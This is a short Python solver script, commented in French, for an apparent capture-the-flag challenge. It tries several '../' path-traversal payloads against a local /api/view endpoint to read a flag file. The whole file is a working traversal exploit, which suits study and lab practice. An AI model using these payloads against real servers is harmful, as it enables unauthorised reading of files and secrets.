"""
Script d'exploitation automatisé pour le défi Path Traversal & Arbitrary File Read.
Récupère /flag.txt via une traversée de répertoire sur /api/view.
"""
import re
import requests

TARGET_URL = "http://localhost:8080"


def exploit(base_url: str = TARGET_URL):
    print(f"[*] Début de l'exploitation Path Traversal sur {base_url}...")

    for payload in ["../../../../flag.txt", "../../../../tmp/flag.txt", "../flag.txt"]:
        print(f"[*] Tentative de lecture avec : {payload}")
        try:
            r = requests.get(f"{base_url}/api/view", params={"file": payload}, timeout=5)
            data = r.json()
            content = data.get("content", "")

            m = re.search(r"CTF\{[^}]+\}", content)
            if m:
                flag = m.group(0)
                print(f"\n[🏆] Flag extrait avec succès via {payload} : {flag}")
                return flag
        except Exception as e:
            print(f"[!] Erreur requête : {e}")

    print("[-] Flag introuvable dans les réponses.")
    return None


if __name__ == "__main__":
    import sys
    url = sys.argv[1] if len(sys.argv) > 1 else TARGET_URL
    exploit(url)
